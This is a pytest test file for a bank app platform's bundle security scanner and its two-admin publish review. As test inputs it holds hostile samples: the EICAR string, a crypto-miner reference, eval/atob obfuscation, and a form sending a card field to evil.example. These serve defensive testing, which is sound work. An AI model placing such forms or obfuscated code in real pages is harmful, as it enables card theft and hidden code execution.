"""Bank app bundle security scan and two-person publish review."""
from __future__ import annotations

import io
import zipfile

from tests.helpers import auth_headers

ORG_ADMIN_PASSWORD = "BankAdmin!12345"
ORG_STAFF_PASSWORD = "UserPass!12345"


def _make_org(client, admin_headers, name: str, email_prefix: str):
    applied = client.post(
        "/api/v1/auth/register-organization",
        json={
            "organization_name": name,
            "contact_email": f"contact@{email_prefix}.test",
            "admin_full_name": f"{name} Admin",
            "admin_email": f"admin@{email_prefix}.test",
            "admin_password": ORG_ADMIN_PASSWORD,
        },
    )
    assert applied.status_code == 201, applied.text
    org = applied.json()["organization"]
    approved = client.patch(
        f"/api/v1/organizations/{org['id']}",
        headers=admin_headers,
        json={"status": "active"},
    )
    assert approved.status_code == 200, approved.text
    admin = auth_headers(client, f"admin@{email_prefix}.test", ORG_ADMIN_PASSWORD)
    return org, admin


def _add_admin(client, org_admin, email: str):
    created = client.post(
        "/api/v1/org/users",
        headers=org_admin,
        json={"email": email, "password": ORG_STAFF_PASSWORD, "role": "org_admin"},
    )
    assert created.status_code == 201, created.text
    return auth_headers(client, email, ORG_STAFF_PASSWORD)


def _zip(entries: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, data in entries.items():
            archive.writestr(name, data)
    return buffer.getvalue()


def _create_app(client, org_admin) -> str:
    created = client.post("/api/v1/org/apps", headers=org_admin, json={"name": "Mobile App"})
    assert created.status_code == 201, created.text
    return created.json()["id"]


def test_security_scan_blocks_malware_and_unsafe_code(client, admin_headers):
    _, alpha_admin = _make_org(client, admin_headers, "Alpha Bank", "alpha")
    app_id = _create_app(client, alpha_admin)
    bundle_url = f"/api/v1/org/apps/{app_id}/bundle"
    headers = {**alpha_admin, "Content-Type": "application/zip"}

    eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    blocked = {
        "eicar": _zip({"index.html": b"<h1>ok</h1>", "app.js": eicar}),
        "miner": _zip({"index.html": b"<h1>ok</h1>", "app.js": b"load('xmrig')"}),
        "eval": _zip({"index.html": b"<h1>ok</h1>", "app.js": b"eval(atob('YWxlcnQoMSk='))"}),
        "function": _zip({"index.html": b"<h1>ok</h1>", "app.js": b"new Function('return 1')()"}),
        "external form": _zip(
            {"index.html": b"<form action='https://evil.example/steal'><input name='card'></form>"}
        ),
        "script form action": _zip({"index.html": b"<form action='javascript:alert(1)'></form>"}),
    }
    for label, payload in blocked.items():
        response = client.post(bundle_url, headers=headers, content=payload)
        assert response.status_code == 422, (label, response.status_code, response.text)
        assert "security scan" in response.json()["detail"].lower(), label

    app = client.get("/api/v1/org/apps", headers=alpha_admin).json()["items"][0]
    assert app["has_bundle"] is False

    # Risky but reviewable patterns are stored as warnings; the bundle stays pending.
    warned = _zip(
        {
            "index.html": b"<h1>ok</h1><iframe src='x.html'></iframe>",
            "app.js": (
                b"localStorage.setItem('a','b');"
                b"fetch('/data.json');"
                b"document.getElementById('p').type='password';"
                b"window.top.location='/';"
            ),
        }
    )
    uploaded = client.post(bundle_url, headers=headers, content=warned)
    assert uploaded.status_code == 200, uploaded.text
    body = uploaded.json()
    assert body["bundle_status"] == "pending"
    summary = body["bundle_scan_summary"]
    assert summary["status"] == "warnings"
    assert summary["warning_count"] >= 4
    rules = {item["rule"] for item in summary["findings"]}
    assert {"browser-storage", "network-api", "credential-input", "frame-escape-attempt"} <= rules


def test_bundle_two_person_approval_and_rejection(client, admin_headers):
    _, alpha_admin = _make_org(client, admin_headers, "Alpha Bank", "alpha")
    alpha_admin2 = _add_admin(client, alpha_admin, "admin2@alpha.test")
    app_id = _create_app(client, alpha_admin)
    bundle_url = f"/api/v1/org/apps/{app_id}/bundle"
    launch_url = f"/api/v1/org/apps/{app_id}/launch"
    download_url = f"/api/v1/org/apps/{app_id}/download"
    headers = {**alpha_admin, "Content-Type": "application/zip"}
    bundle = _zip({"index.html": b"<!doctype html><h1>Alpha</h1>", "app.js": b"console.log('ok')"})

    uploaded = client.post(bundle_url, headers=headers, content=bundle)
    assert uploaded.status_code == 200, uploaded.text

    # Rejection by a second admin.
    rejected = client.post(
        f"{bundle_url}/reject",
        headers=alpha_admin2,
        json={"note": "Please remove the test banner."},
    )
    assert rejected.status_code == 200, rejected.text
    rejected_body = rejected.json()
    assert rejected_body["bundle_status"] == "rejected"
    assert rejected_body["bundle_review_note"] == "Please remove the test banner."
    assert rejected_body["bundle_approved_by"] == ""
    assert client.post(launch_url, headers=alpha_admin).status_code == 409
    assert client.get(download_url, headers=alpha_admin).status_code == 409
    assert client.post(f"{bundle_url}/approve", headers=alpha_admin2).status_code == 409

    # A fresh upload starts a new pending review; approval by the other admin publishes it.
    reuploaded = client.post(bundle_url, headers=headers, content=bundle)
    assert reuploaded.status_code == 200
    assert reuploaded.json()["bundle_status"] == "pending"
    assert reuploaded.json()["bundle_review_note"] == ""
    approved = client.post(f"{bundle_url}/approve", headers=alpha_admin2)
    assert approved.status_code == 200, approved.text
    assert approved.json()["bundle_status"] == "approved"
    assert approved.json()["bundle_approved_by"] == "admin2@alpha.test"
    launched = client.post(launch_url, headers=alpha_admin)
    assert launched.status_code == 200, launched.text
    assert client.get(download_url, headers=alpha_admin).status_code == 200

    audit = client.get("/api/v1/audit?page_size=100", headers=admin_headers).json()["items"]
    actions = {item["action"] for item in audit}
    assert {"org.app.bundle_approved", "org.app.bundle_rejected"} <= actions
